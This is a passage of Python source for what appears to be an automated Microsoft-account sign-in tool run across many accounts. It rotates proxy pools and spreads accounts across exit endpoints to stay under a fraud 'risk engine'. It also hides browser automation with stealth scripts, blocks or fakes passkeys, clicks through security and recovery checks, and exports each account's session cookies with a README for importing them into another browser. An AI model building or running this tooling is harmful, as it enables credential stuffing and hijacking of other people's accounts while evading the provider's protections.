    return sorted(seen.values(), key=lambda r: (-r["lines"], r["country"]))


def health_rows(health, geo=None):
    """The health table: proxy, ok, latency, country, region, score, note.

    `ok` is TEXT, not a bool - a bool column draws as a bare square that reads
    as unchecked on a phone even when every node answered.
    """
    geo = geo or {}
    out = []
    for r in (health or {}).get("rows") or []:
        try:
            line = r[0]
        except Exception:
            continue
        rec = _geo_rec(geo.get(_strip_tag(line)))
        try:
            ms = float(r[3] if len(r) > 3 else 0.0)
        except Exception:
            ms = 0.0
        out.append({
            "proxy": line,
            "ok": "ok" if r[1] else "fail",
            "latency": int(round(ms)),
            "country": rec["country"],
            "region": rec["region"],
            "score": int(r[4] if len(r) > 4 else 0),
            "note": str(r[2] if len(r) > 2 else ""),
        })
    return out


def dead_endpoints(health, limit=25):
    """Hosts that never answered, worst first. A dead host is the host's fault."""
    seen = {}
    for r in (health or {}).get("rows") or []:
        try:
            if r[1]:
                continue
            line = r[0]
        except Exception:
            continue
        host = _geo_host(line) or line
        rec = seen.setdefault(host, {"endpoint": host, "lines": 0,
                                     "note": str(r[2] if len(r) > 2 else "")})
        rec["lines"] += 1
    return sorted(seen.values(), key=lambda d: -d["lines"])[:max(1, int(limit or 25))]


def pool_summary(lines, health=None):
    """Line, address, sub-user and key counts. 140 lines over 10 IPs is 10 IPs."""
    lines = [l for l in (lines or []) if not is_direct(l)]
    ips, keys, subs = set(), set(), set()
    for line in lines:
        host = _geo_host(line)
        if host:
            ips.add(host)
        key, sub = _identities(line)
        if key:
            keys.add(key)
        if sub:
            subs.add(sub)
    return {"lines": len(lines), "ips": len(ips), "keys": len(keys),
            "sub_users": len(subs),
            "alive": int((health or {}).get("alive") or 0),
            "dead": int((health or {}).get("dead") or 0),
            "best": int((health or {}).get("best_score") or 0),
            "avg": int((health or {}).get("avg_score") or 0)}


def _endpoint_key(line):
    """The host:port an egress actually exits through, or '' when unparsable.

    A pool of 140 lines on one provider is often 4-5 distinct endpoints, and
    two accounts in one run must not both look like "the 40th line" - what the
    risk engine sees is the endpoint, not the line number. `accounts_per_proxy`
    counts this set so its warn fires on the real exposure, not on a line count
    that divides 26 by 140 and reads 0.2.
    """
    conf = parse_proxy(line)
    if conf is not None:
        return str(conf.get("server") or "").lower()
    # Direct lines and anything that did not parse still count, so two direct
    # entries are not folded into one egress.
    raw = str(line or "").strip()
    if not raw:
        return ""
    return raw if is_direct(raw) else _strip_tag(raw).lower()


def probe_proxies(lines, timeout=GATE_PROBE_TIMEOUT, threads=GATE_PROBE_THREADS):
    """TCP reachability and latency per proxy. [(line, ok, note, ms)]."""
    items = [l for l in (lines or []) if not is_direct(l)]
    if not items:
        return []
    rows = [None] * len(items)

    def one(i):
        line = items[i]
        conf = parse_proxy(line)
        if conf is None:
            rows[i] = (line, False, "does not parse", 0.0)
            return
        hostport = conf["server"].split("://", 1)[-1]
        host, _, port = hostport.rpartition(":")
        started = time.time()
        try:
            with socket.create_connection((host, int(port)), timeout=timeout):
                ms = (time.time() - started) * 1000.0
                rows[i] = (line, True, "tcp ok in %.0f ms" % ms, ms)
        except Exception as exc:
            rows[i] = (line, False, "%s: %s" % (type(exc).__name__, exc), 0.0)

    with ThreadPoolExecutor(max_workers=max(1, min(int(threads or 8), 40))) as ex:
        list(ex.map(one, range(len(items))))
    return [r for r in rows if r]


def score_ms(ms, ok):
    """0-100 from latency. Dead is 0, fast is 100."""
    if not ok:
        return 0
    ms = float(ms or 0.0)
    if ms <= SCORE_FAST_MS:
        return 100
    if ms >= SCORE_SLOW_MS:
        return 0
    span = SCORE_SLOW_MS - SCORE_FAST_MS
    return int(round(100.0 * (SCORE_SLOW_MS - ms) / span))


def score_rows(rows):
    """Attach a score to each probe row. [(line, ok, note, ms, score)]."""
    return [(r[0], r[1], r[2], r[3] if len(r) > 3 else 0.0,
             score_ms(r[3] if len(r) > 3 else 0.0, r[1])) for r in (rows or [])]


def filter_pool(lines, pool_set="all", country="", min_score=MIN_SCORE,
                scores=None):
    """Apply a pool set and a minimum score. (kept, dropped, note, fell_back).

    An untagged pool under `us_only`/`country` drops EVERY line, which would
    silently send the run direct. When the filter empties the pool it falls back
    to the whole pool and says so.

    The note names what it KEPT and what it dropped, by country. "28 line(s)
    dropped: no 'us' tag" was accurate on a 112-US pool and still read as a
    failure, because it never said 112 were kept.
    """
    lines = list(lines or [])
    if pool_set == "us_only":
        want = "us"
    elif pool_set == "country":
        want = (country or "").strip().lower()
    else:
        want = ""
    kept, dropped = [], []
    for line in lines:
        if want and not is_direct(line):
            if _tagged_country(line) != want:
                dropped.append(line)
                continue
        if scores and min_score:
            sc = scores.get(line)
            if sc is not None and sc < int(min_score):
                dropped.append(line)
                continue
        kept.append(line)
    note = ""
    fell_back = False
    real_kept = [l for l in kept if not is_direct(l)]
    real_total = len([l for l in lines if not is_direct(l)])
    if want and dropped and not real_kept:
        kept = list(lines)
        dropped = []
        fell_back = True
        note = ("no line carries a '%s' tag - fell back to the whole pool"
                % want)
    elif want and dropped:
        census = {}
        for line in dropped:
            cc = _tagged_country(line)
            if cc == want:
                cc = "under the score floor"
            cc = cc or "untagged"
            census[cc] = census.get(cc, 0) + 1
        bits = ", ".join("%d %s" % (n, cc) for cc, n
                         in sorted(census.items(), key=lambda kv: (-kv[1], kv[0])))
        note = ("%d of %d line(s) kept for '%s'; %d dropped (%s)"
                % (len(real_kept), real_total, want, len(dropped), bits))
    elif want and real_kept:
        note = "every line carries a '%s' tag - all %d kept" % (want, len(real_kept))
    elif want:
        note = "no country tag on the pool - every line kept"
    return kept, dropped, note, fell_back


def order_pool(lines, scores=None, direct_fallback=False):
    """Best-scoring first; the operator's own connection last if allowed."""
    real = [l for l in (lines or []) if not is_direct(l)]
    direct = [l for l in (lines or []) if is_direct(l)]
    if scores:
        real.sort(key=lambda l: scores.get(l, 0), reverse=True)
    else:
        random.shuffle(real)
    if direct_fallback and not direct:
        direct = [DIRECT_PREFIX + "own"]
    return real + direct


def accounts_per_proxy(account_count, pool):
    """Accounts per real egress in one run. 0.0 when the pool is direct only.

    Counts UNIQUE host:port endpoints, not lines. A pool of 140 lines on one
    provider with the same IP:port under different keys is one egress, not 140;
    dividing 26 accounts by 140 lines gives 0.2 and never trips the
    ACCOUNTS_PER_PROXY_WARN gate, even when the real answer is 5 accounts on
    one exit node. The risk engine sees the exit node, so that is what the
    division has to be over.
    """
    endpoints = set()
    for p in (pool or []):
        if is_direct(p):
            continue
        key = _endpoint_key(p)
        if key:
            endpoints.add(key)
    if not endpoints:
        return 0.0
    return float(account_count) / float(len(endpoints))


def _proxy_url(conf):
    url = conf.get("server") or ""
    if conf.get("username"):
        scheme, _, rest = url.partition("://")
        url = "%s://%s:%s@%s" % (scheme, conf["username"],
                                 conf.get("password") or "", rest)
    return url


def probe_connect(lines, timeout=CONNECT_TIMEOUT, threads=CONNECT_THREADS):
    """Push a real HTTPS request through each given proxy. [(line, ok, note)]."""
    items = [l for l in (lines or []) if not is_direct(l)]
    if requests is None or not items:
        return []
    rows = [None] * len(items)

    def one(i):
        line = items[i]
        conf = parse_proxy(line)
        if conf is None:
            rows[i] = (line, False, "does not parse")
            return
        started = time.time()
        try:
            resp = requests.get(
                MS_LOGIN_URL, proxies={"http": _proxy_url(conf),
                                       "https": _proxy_url(conf)},
                timeout=timeout, stream=True,
                headers={"User-Agent": "Mozilla/5.0"})
            code = resp.status_code
            try:
                resp.close()
            except Exception:
                pass
            rows[i] = (line, 200 <= code < 500,
                       "https %d in %.0f ms" % (code, (time.time() - started) * 1000))
        except Exception as exc:
            rows[i] = (line, False, "%s" % type(exc).__name__)

    with ThreadPoolExecutor(max_workers=max(1, min(int(threads or 6),
                                                  len(items)))) as ex:
        list(ex.map(one, range(len(items))))
    return [r for r in rows if r]


def pool_health(lines, timeout=GATE_PROBE_TIMEOUT, threads=GATE_PROBE_THREADS,
                sample=CONNECT_SAMPLE):
    """TCP over the pool, HTTPS over an evenly spaced sample of the survivors."""
    rows = score_rows(probe_proxies(lines, timeout, threads))
    total = len(rows)
    alive = sum(1 for r in rows if r[1])
    alive_rows = [r for r in rows if r[1]]
    picked = []
    if alive_rows and int(sample or 0) > 0:
        step = max(1, len(alive_rows) // int(sample))
        picked = [r[0] for r in alive_rows[::step][:int(sample)]]
    conn = probe_connect(picked) if picked else []
    best = max([r[4] for r in rows] or [0])
    avg = int(sum(r[4] for r in rows) / total) if total else 0
    return {"total": total, "alive": alive, "dead": total - alive,
            "fraction": (alive / float(total)) if total else 0.0, "rows": rows,
            "connect": conn, "connect_total": len(conn),
            "connect_alive": sum(1 for r in conn if r[1]),
            "best_score": best, "avg_score": avg}


def gate_pool(health, min_alive=GATE_MIN_ALIVE, min_fraction=GATE_MIN_FRACTION,
              min_score=MIN_SCORE):
    """(ok, code, message). code: direct | dead | thin | connect | score | ok."""
    total = int((health or {}).get("total") or 0)
    alive = int((health or {}).get("alive") or 0)
    if total == 0:
        return True, "direct", "no proxies - the run uses your own IP"
    if alive == 0:
        return False, "dead", "0 of %d proxies reachable - every account would " \
                              "come back as an error" % total
    floor = max(1, int(min_alive or 1))
    if alive < floor:
        return False, "thin", "only %d of %d reachable, floor is %d" % (alive, total, floor)
    frac = alive / float(total)
    if frac < float(min_fraction or 0):
        return False, "thin", "%d of %d reachable (%.0f%%), floor is %.0f%%" % (
            alive, total, frac * 100.0, float(min_fraction or 0) * 100.0)
    conn = int((health or {}).get("connect_total") or 0)
    conn_ok = int((health or {}).get("connect_alive") or 0)
    if conn and conn_ok == 0:
        return False, "connect", ("TCP opens but 0 of %d sampled nodes carried "
                                  "HTTPS - the browser would time out" % conn)
    best = int((health or {}).get("best_score") or 0)
    if min_score and best < int(min_score):
        return False, "score", "best score %d is under the floor of %d" % (
            best, int(min_score))
    tail = (" - best score %d, %d of %d sampled nodes carry HTTPS"
            % (best, conn_ok, conn)) if conn else ""
    return True, "ok", "%d of %d reachable (%.0f%%)%s" % (
        alive, total, frac * 100.0, tail)


def webshare_pull(keys, max_pages=20, page_size=250, timeout=8.0):
    """Proxy lines for every Webshare API key. (lines, notes)."""
    if requests is None:
        return [], ["requests is not installed"]
    out, notes = [], []
    for idx, key in enumerate([k.strip() for k in (keys or []) if k.strip()]):
        got = 0
        page = 1
        while page <= max_pages:
            try:
                resp = requests.get(
                    WEBSHARE_API,
                    params={"mode": "direct", "page": page, "page_size": page_size},
                    headers={"Authorization": "Token " + key},
                    timeout=timeout)
            except Exception as exc:
                notes.append("key #%d page %d: %s" % (idx + 1, page,
                                                      type(exc).__name__))
                break
            if resp.status_code != 200:
                notes.append("key #%d answered HTTP %d" % (idx + 1, resp.status_code))
                break
            try:
                data = resp.json() or {}
            except Exception:
                notes.append("key #%d returned non-JSON" % (idx + 1))
                break
            results = data.get("results") or []
            for item in results:
                ip = item.get("proxy_address")
                port = item.get("port")
                user = item.get("username")
                pwd = item.get("password")
                cc = (item.get("country_code") or "").lower()
                if not ip or not port:
                    continue
                line = ("%s:%s@%s:%s" % (user, pwd, ip, port)) if user and pwd \
                    else ("%s:%s" % (ip, port))
                if cc:
                    line += "|" + cc
                out.append(line)
                got += 1
            if not data.get("next") or len(results) < page_size:
                break
            page += 1
        notes.append("key #%d: %d line(s)" % (idx + 1, got))
    return list(dict.fromkeys(out)), notes


def _slug(email):
    return re.sub(r"[^A-Za-z0-9@._-]+", "_", str(email or ""))[:80] or "acct"


def _same_site(value):
    v = str(value or "").lower()
    return {"lax": "lax", "strict": "strict", "none": "no_restriction"}.get(
        v, "unspecified")


def to_cookie_editor(cookies):
    out = []
    for c in cookies or []:
        dom = str(c.get("domain") or "")
        try:
            exp = float(c.get("expires"))
        except Exception:
            exp = -1.0
        out.append({
            "domain": dom,
            "expirationDate": exp if exp > 0 else -1,
            "hostOnly": not dom.startswith("."),
            "httpOnly": bool(c.get("httpOnly")),
            "name": str(c.get("name") or ""),
            "path": str(c.get("path") or "/"),
            "sameSite": _same_site(c.get("sameSite")),
            "secure": bool(c.get("secure")),
            "session": exp <= 0,
            "storeId": "0",
            "value": str(c.get("value") or ""),
        })
    return out


def to_netscape(cookies):
    lines = ["# Netscape HTTP Cookie File"]
    for c in to_cookie_editor(cookies):
        lines.append("\t".join([
            c["domain"], "FALSE" if c["hostOnly"] else "TRUE", c["path"],
            "TRUE" if c["secure"] else "FALSE",
            str(int(c["expirationDate"]) if c["expirationDate"] > 0 else 0),
            c["name"], c["value"]]))
    return "\n".join(lines) + "\n"


def key_cookies(cookies):
    picked = {}
    for c in cookies or []:
        name = c.get("name")
        if name in KEY_COOKIE_NAMES and name not in picked:
            picked[name] = c
    return [picked[n] for n in KEY_COOKIE_ORDER if n in picked]


def _cookie_host(cookie):
    """The import host a cookie belongs to, or '' when it belongs to none."""
    dom = str((cookie or {}).get("domain") or "").lstrip(".").lower()
    best = ""
    for host in IMPORT_HOSTS:
        if dom == host or dom.endswith("." + host):
            if len(host) > len(best):
                best = host
    return best


def split_by_host(cookies):
    """{host: [cookies]} for the three import hosts, in IMPORT_HOSTS order."""
    out = {host: [] for host in IMPORT_HOSTS}
    for c in cookies or []:
        host = _cookie_host(c)
        if host:
            out[host].append(c)
    return out


_IMPORT_README = """Import order - destination hosts FIRST, the login host LAST
======================================================================

1. account.microsoft.com    URL field: https://account.microsoft.com
2. account.live.com         URL field: https://account.live.com
3. login.live.com           URL field: https://login.live.com

The URL field for the third file must be exactly https://login.live.com -
no path, no trailing slash - or the __Host- cookie is rejected outright.

Before each import: shields OFF for microsoft.com and live.com, and CLEAR that
host's cookies first. A __Host- cookie is refused while a shield is on, and it
fails silently.

Why the order is fixed: amsc is issued per host with different values, and the
login host carries the freshest one. It must land after the destinations are
already populated.

WHAT COOKIES CANNOT CARRY
-------------------------
The MSAL token cache lives in localStorage, not in cookies. The cookies get you
a page; the cache is what stops a page that wants a fresh token falling back to
the sign-in shell. storage_state.json is the artefact that carries localStorage.
"""


def save_session(cookies, state, email, out_dir):
    """The jar, per host and whole, plus the storage_state and a README."""
    if not out_dir:
        return {}
    slug = _slug(email)
    try:
        os.makedirs(out_dir, exist_ok=True)
    except Exception:
        return {}
    written = {}
    try:
        p = os.path.join(out_dir, slug + "_cookie_editor.json")
        with open(p, "w", encoding="utf-8") as fh:
            json.dump(to_cookie_editor(cookies), fh, indent=2)
        written["cookie_editor"] = p
        p = os.path.join(out_dir, slug + "_cookies.txt")
        with open(p, "w", encoding="utf-8") as fh:
            fh.write(to_netscape(cookies))
        written["netscape"] = p
        p = os.path.join(out_dir, slug + "_key_cookies.json")
        with open(p, "w", encoding="utf-8") as fh:
            json.dump(to_cookie_editor(key_cookies(cookies)), fh, indent=2)
        written["key_only"] = p

        # The three files a real browser import needs, in the working order.
        for n, host in enumerate(IMPORT_HOSTS, start=1):
            part = split_by_host(cookies).get(host) or []
            if not part:
                continue
            p = os.path.join(out_dir, "%s_import%d_%s.json" % (slug, n, host))
            with open(p, "w", encoding="utf-8") as fh:
                json.dump(to_cookie_editor(part), fh, indent=2)
            written["import_%d_%s" % (n, host)] = p

        p = os.path.join(out_dir, slug + "_IMPORT_README.txt")
        with open(p, "w", encoding="utf-8") as fh:
            fh.write(_IMPORT_README)
        written["import_readme"] = p

        if state:
            p = os.path.join(out_dir, slug + "_storage_state.json")
            with open(p, "w", encoding="utf-8") as fh:
                json.dump(state, fh, indent=2)
            written["storage_state"] = p
    except Exception:
        pass
    return written


def load_state(email, out_dir):
    """The account's own saved storage_state, or None."""
    if not out_dir:
        return None
    path = os.path.join(out_dir, _slug(email) + "_storage_state.json")
    try:
        with open(path, encoding="utf-8") as fh:
            data = json.load(fh)
    except Exception:
        return None
    return data if isinstance(data, dict) else None


def append_trace(path, line):
    if not path:
        return
    try:
        with _LOCK_IO:
            folder = os.path.dirname(path)
            if folder:
                os.makedirs(folder, exist_ok=True)
            with open(path, "a", encoding="utf-8") as fh:
                fh.write(line + "\n")
    except Exception:
        pass


def datetime_stamp():
    now = time.time()
    return time.strftime("%H:%M:%S", time.localtime(now)) + ".%03d" % int(
        (now % 1) * 1000)


# --------------------------------------------------------------------- browser
def _launch(playwright, proxy=None):
    args = ["--no-sandbox", "--disable-setuid-sandbox", "--disable-dev-shm-usage",
            "--disable-blink-features=AutomationControlled",
            "--enable-unsafe-swiftshader",
            "--disable-features=IsolateOrigins,site-per-process"]
    kw = {"headless": True, "args": args}
    if proxy:
        kw["proxy"] = proxy
    return playwright.chromium.launch(**kw)


def _context(browser, mode="block", stealth=True):
    ctx = browser.new_context(
        viewport={"width": 1366, "height": 820},
        user_agent=("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                    "AppleWebKit/537.36 (KHTML, like Gecko) "
                    "Chrome/121.0.0.0 Safari/537.36"),
        locale="en-US",
        timezone_id="America/Los_Angeles",
        device_scale_factor=1,
        color_scheme="light",
    )
    if stealth:
        try:
            ctx.add_init_script(STEALTH_JS)
        except Exception:
            pass
    else:
        try:
            ctx.add_init_script(
                "Object.defineProperty(navigator,'webdriver',{get:()=>undefined});")
        except Exception:
            pass
    if mode != "passkey":
        try:
            ctx.add_init_script(BLOCK_PASSKEY_JS)
        except Exception:
            pass
    return ctx


def _virtual_authenticator(ctx, page):
    try:
        cdp = ctx.new_cdp_session(page)
        cdp.send("WebAuthn.enable", {})
        cdp.send("WebAuthn.addVirtualAuthenticator", {"options": {
            "protocol": "ctap2", "transport": "internal",
            "hasResidentKey": True, "hasUserVerification": True,
            "isUserVerified": True, "automaticPresenceSimulation": True}})
        return True
    except Exception:
        return False


def _visible(page, selectors, timeout=20.0, stop_on=None):
    """First selector that becomes visible, inside ONE total budget.

    The old form waited the FULL timeout on each selector in turn, so a page
    with no email field cost three times the budget and the transport retry
    multiplied that again. This polls them together and returns the moment a
    terminal page (throttle / lock / no-account) is on screen, because no field
    is coming. `_await_email` is the address-step caller and adds the exits for
    a blank page, the recovery shell and a hard passkey screen.
    """
    end = time.time() + max(0.5, float(timeout or 20.0))
    signals = _EARLY_STOP if stop_on is None else tuple(stop_on)
    tick = 0
    while True:
        for sel in selectors:
            try:
                loc = page.locator(sel).first
                if loc.count() and loc.is_visible():
                    return sel
            except Exception:
                continue
        if time.time() >= end:
            return None
        tick += 1
        if signals and tick % 3 == 0:
            body = _body(page)
            if any(sig in body for sig in signals):
                return None
        time.sleep(0.25)


def _password_visible(page):
    for sel in SEL_PASSWORD:
        try:
            loc = page.locator(sel).first
            if loc.count() and loc.is_visible():
                return sel
        except Exception:
            continue
    return None


def _on_login_host(url):
    u = str(url or "").lower()
    return any(h in u for h in _LOGIN_HOSTS)


def _on_interstitial(url):
    u = str(url or "").lower()
    return any(h in u for h in _INTERSTITIAL)


def _press(page, loc, budget_ms, t, pattern, how):
    t("CLICK", "escape visible (%s): %r" % (how, pattern))
    try:
        loc.click(timeout=budget_ms)
    except Exception:
        loc.click(timeout=budget_ms, force=True)
    t("CLICK", "escape clicked (%s): %r" % (how, pattern))
    return pattern


def _click_escape(page, t, budget_ms=1500):
    """Click the first escape hatch on screen. Returns the pattern or None.

    Button, then link, then a bare text match: "Sign in another way" is a link
    on the fingerprint screen and a button-only search found nothing there.
    """
    for pattern in PASSKEY_ESCAPES:
        for role in ("button", "link"):
            try:
                loc = page.get_by_role(role, name=re.compile(pattern, re.I)).first
                if not loc.count():
                    continue
                return _press(page, loc, budget_ms, t, pattern, role)
            except Exception as exc:
                t("DOM", "escape %r as %s not clickable: %s"
                  % (pattern, role, type(exc).__name__))
                continue
        try:
            loc = page.get_by_text(re.compile(pattern, re.I)).first
            if loc.count():
                return _press(page, loc, budget_ms, t, pattern, "text")
        except Exception:
            continue
    return None


def _wait_escape(page, t, budget=ESCAPE_WAIT):
    """Click an escape, re-scanning while the page paints.

    One sweep is over in ~90 ms, so a single call against a page that has not
    rendered yet always answered "no escape" and the passkey recovery gave up on
    the first frame. This keeps looking for a budget instead.
    """
    end = time.time() + max(0.5, float(budget or ESCAPE_WAIT))
    while True:
        got = _click_escape(page, t, 1500)
        if got:
            return got
        if time.time() >= end:
            return None
        time.sleep(0.5)


def _press_primary(page, t, budget_ms=4000):
    """Press the page's own primary action. SEL_SUBMIT first - generic."""
    for sel in (SEL_SUBMIT + ("#iLandingViewAction", "input[type='submit']",
                              "button:has-text('Next')")):
        try:
            page.click(sel, timeout=budget_ms)
            t("CLICK", "primary pressed via %s" % sel)
            return True
        except Exception:
            continue
    try:
        loc = page.get_by_role("button", name=re.compile(r"^\s*next\s*$", re.I)).first
        if loc.count():
            loc.click(timeout=budget_ms)
            t("CLICK", "primary pressed via role=button 'Next'")
            return True
    except Exception:
        pass
    return False


# The page's own control first, SEL_SUBMIT last. On account.live.com/recover and
# on the nudge page none of SEL_SUBMIT's three selectors exists, so leading with
# them at 4 s each cost 12 s before the right button was even tried.
_SECURE_PRESS = ("#iLandingViewAction", "input[type='submit']",
                 "button[type='submit']", "#idSIButton9")


def _press_fast(page, t, selectors=_SECURE_PRESS, budget_ms=SECURE_PRESS_MS):
    """Press a page control in the given order. True when one was pressed."""
    for sel in selectors:
        try:
            loc = page.locator(sel).first
            if not loc.count() or not loc.is_visible():
                continue
            try:
                loc.click(timeout=budget_ms)
            except Exception:
                loc.click(timeout=budget_ms, force=True)
            t("CLICK", "primary pressed via %s" % sel)
            return True
        except Exception:
            continue
    try:
        loc = page.get_by_role(
            "button", name=re.compile(r"^\s*(next|continue|verify|yes)\s*$",
                                      re.I)).first
        if loc.count():
            loc.click(timeout=budget_ms)
            t("CLICK", "primary pressed via role=button")
            return True
    except Exception:
        pass
    return False


def _press_yes(page, t):
    """Answer the stay-signed-in prompt. This is what mints __Host-MSAAUTHP."""
    for sel in ("#idSIButton9", "button:has-text('Yes')",
                "button[type='submit'][data-testid='primaryButton']"):
        try:
            page.click(sel, timeout=2500)
            t("CLICK", "stay-signed-in accepted via %s" % sel)
            return True
        except Exception:
            continue
    return False


def _body(page):
    try:
        return (page.inner_text("body") or "").lower()
    except Exception:
        return ""


def _ar_shell(url):
    """True on an account.live.com recovery shell - a page with no address field."""
    u = str(url or "").lower()
    return any(sig in u for sig in AR_SHELLS)


def _page_blank(page):
    """True when the document shows neither text nor a single VISIBLE control.

    `count()` is not enough: the login shell keeps hidden anchors and inputs in
    the DOM while it paints nothing, so a count-based test answered "not blank"
    on a white page and the whole budget was waited anyway. innerText ignores
    hidden nodes, and is_visible() settles the rest.
    """
    try:
        if page.evaluate(
                "() => document.body ? document.body.innerText.trim().length : 0"):
            return False
    except Exception:
        pass
    for sel in ("input", "button", "a[href]", "[role='button']"):
        try:
            loc = page.locator(sel).first
            if loc.count() and loc.is_visible():
                return False
        except Exception:
            continue
    return True


def _drop_cookies(page):
    """Clear the context's cookies - the warm profile has gone stale."""
    try:
        page.context.clear_cookies()
    except Exception:
        pass


def _await_email(page, t, budget=EMAIL_BUDGET):
    """The email field, with the shell, blank and passkey exits.

    Returns (selector, why) - `why` is `terminal`, `blank`, `shell`, `passkey`
    or ''.

    The shell test runs BEFORE the body test. account.live.com/recover and
    /ar/cancel both carry "unusual activity", which `_EARLY_STOP` matches
    through `_LOCK`, so the body test fired on the shell and the account was
    written off as `locked` in under four seconds - nineteen of twenty-six
    accounts in one run, that way. The shell is cleared and the login page
    re-taken instead.
    """
    end = time.time() + max(3.0, float(budget or EMAIL_BUDGET))
    recoveries = 0
    blank = 0
    while True:
        for sel in SEL_EMAIL:
            try:
                loc = page.locator(sel).first
                if loc.count() and loc.is_visible():
                    return sel, ""
            except Exception:
                continue
        url = page.url or ""
        if _ar_shell(url) and recoveries < AR_RECOVER:
            recoveries += 1
            t("WARN", "landed on the account.live.com recovery shell - the warm "
                      "cookies are stale, clearing them and going back to the "
                      "login page (%d/%d)" % (recoveries, AR_RECOVER))
            _probe(page, "recovery-shell", kind="signal", shot=True)
            _drop_cookies(page)
            try:
                page.goto(MS_LOGIN_URL, wait_until="domcontentloaded",
                          timeout=30000)
            except Exception as exc:
                t("WARN", "return to the login page failed: %s"
                  % type(exc).__name__)
            time.sleep(0.8)
            blank = 0
            continue
        body = _body(page)
        if any(sig in body for sig in _EARLY_STOP):
            return None, "terminal"
        if any(sig in body for sig in _PASSKEY_HARD):
            return None, "passkey"
        if _page_blank(page):
            blank += 1
            if blank >= 2:
                t("WARN", "the login page is blank - nothing visible painted")
                _probe(page, "blank-landing", kind="signal", shot=True)
                return None, "blank"
        else:
            blank = 0
        if time.time() >= end:
            return None, "shell" if _ar_shell(url) else ""
        time.sleep(0.4)


def _fingerprint(page):
    """(url, body length) - what a security-check press is judged by."""
    try:
        url = page.url or ""
    except Exception:
        url = ""
    body = _body(page)
    return url, len(body)


def _pick_proof(page, t):
    """Select a proof option on the security page so Next has something to do.

    "Help us secure your account" presents radio choices - email a code, use the
    authenticator - above its button. With nothing selected the page's own Next
    re-renders itself and looks exactly like a dead button, which is why two
    presses in a row left madara1292004 on the same screen.
    """
    for sel in ("input[type='radio']:not([disabled])", "[role='radio']"):
        try:
            loc = page.locator(sel)
            count = min(loc.count(), 8)
        except Exception:
            continue
        for i in range(count):
            try:
                item = loc.nth(i)
                if not item.is_visible():
                    continue
                checked = False
                try:
                    checked = bool(item.evaluate("el => !!el.checked"))
                except Exception:
                    pass
                if checked:
                    return True
                item.click(timeout=2500)
                t("CLICK", "proof option %d selected" % (i + 1))
                time.sleep(0.4)
                return True
            except Exception:
                continue
    return False


def _press_secure(page, t):
    """Press the security page forward, then report whether the page moved.

    A click that returns is not progress: the gate re-renders itself when it has
    nothing selected. Select a proof, press, then compare a fingerprint of the
    page and wait for it to change. Only a changed page counts.
    """
    before = _fingerprint(page)
    picked = _pick_proof(page, t)
    pressed = _press_fast(page, t)
    if not pressed:
        try:
            page.evaluate(
                "() => { const f = document.querySelector('form');"
                " if (f) { if (f.requestSubmit) f.requestSubmit();"
                " else f.submit(); } }")
            t("CLICK", "security page form submitted from JS")
            pressed = True
        except Exception:
            pass
    if not pressed:
        t("WARN", "no primary control on the security page (proof picked: %s)"
          % picked)
        return False
    end = time.time() + SECURE_STEP_BUDGET
    while time.time() < end:
        time.sleep(0.4)
        now = _fingerprint(page)
        if now[0] != before[0] or abs(now[1] - before[1]) > 40:
            t("STEP", "security page moved (%d -> %d chars of body)"
              % (before[1], now[1]))
            return True
    t("WARN", "security page did not move after the press")
    return False


def _settle_secure(page, t, budget=SECURE_SETTLE):
    """After a security-check press: a signal, or a page that stopped moving.

    `_settle`'s 30 s was being spent on a page that had already finished
    changing. This returns the moment a recognised signal is on screen and calls
    a page that has been still for SECURE_QUIET seconds `held`.
    """
    end = time.time() + budget
    last = _fingerprint(page)
    quiet_since = None
    while time.time() < end:
        url = (page.url or "").lower()
        body = _body(page)
        if any(h in url for h in _SUCCESS_HOSTS) and not _on_login_host(url):
            t("NAV", "left the login host: %s" % page.url)
            return "left"
        if "stay signed in" in body:
            t("DOM", "stay-signed-in prompt")
            return "kmsi"
        for token, group in (("no-account", _NOACCT), ("2fa", _2FA),
                             ("throttle", _THROTTLE), ("nudge", _NUDGE),
                             ("locked", _LOCK)):
            hit = next((s for s in group if s in body), None)
            if hit:
                t("DOM", "signal: %s (%r)" % (token, hit))
                _probe(page, "signal-%s" % token, kind="signal", shot=True)
                return token
        now = _fingerprint(page)
        if now != last:
            last = now
            quiet_since = None
        elif quiet_since is None:
            quiet_since = time.time()
        elif (time.time() - quiet_since) > SECURE_QUIET:
            t("WARN", "security page stopped changing without a recognised "
                      "signal")
            return "held"
        time.sleep(0.4)
    t("WARN", "security page settle budget spent")
    return "held"


def _nudge_forward(page, t):
    """Press a recovery nudge through and answer stay-signed-in if it appears.

    "Help us protect your account" is not a factor - and __Host-MSAAUTHP is
    minted AFTER it. Returns the token after the press, which is often `secure`:
    the caller runs the gate loop on whatever comes back.
    """
    if not _press_fast(page, t):
        t("WARN", "no button on the nudge page")
        return "nudge"
    token = _settle(page, t, 8)
    if token == "kmsi":
        _press_yes(page, t)
        token = _settle(page, t, 8)
    return token


def _fill(page, selector, value, t, human=True):
    try:
        page.fill(selector, value)
        if human:
            _jitter(HUMAN_FILL)
        return True
    except Exception as exc:
        t("WARN", "fill failed on %s (%s), retrying forced"
          % (selector, type(exc).__name__))
    try:
        page.fill(selector, value, force=True)
        if human:
            _jitter(HUMAN_FILL)
        return True
    except Exception as exc:
        t("WARN", "forced fill failed: %s" % type(exc).__name__)
    try:
        page.eval_on_selector(
            selector,
            "el => { el.value = %s; el.dispatchEvent(new Event('input',{bubbles:true}));"
            " el.dispatchEvent(new Event('change',{bubbles:true})); }"
            % json.dumps(value))
        return True
    except Exception as exc:
        t("BAD", "js fill failed: %s" % type(exc).__name__)
        return False


def _submit(page, t, field=None, human=True):
    if human:
        _jitter(HUMAN_SUBMIT)
    for sel in SEL_SUBMIT:
        try:
            page.click(sel, timeout=5000)
            t("CLICK", "password submitted via %s" % sel)
            return True
        except Exception:
            continue
    if field:
        try:
            page.press(field, "Enter")
            t("CLICK", "password submitted via Enter")
            return True
        except Exception:
            pass
    return False


def _wait_password(page, t, budget=25.0):
    end = time.time() + budget
    clicked = 0
    while time.time() < end:
        sel = _password_visible(page)
        if sel:
            t("DOM", "password field visible: %s" % sel)
            return True
        url = (page.url or "").lower()
        if any(h in url for h in _SUCCESS_HOSTS) and not _on_login_host(url):
            t("NAV", "left the login host without a password field")
            return False
        body = _body(page)
        if any(sig in body for sig in _PASSKEY):
            t("WARN", "passkey screen present")
            _probe(page, "passkey-screen", kind="signal", shot=True)
        if clicked < 10:
            if _click_escape(page, t):
                clicked += 1
                time.sleep(1.0)
                continue
            if "passkey" in body or "verifying" in body:
                for sel2 in SEL_SUBMIT:
                    try:
                        page.click(sel2, timeout=1500)
                        t("CLICK", "re-pressed submit on the passkey screen")
                        break
                    except Exception:
                        continue
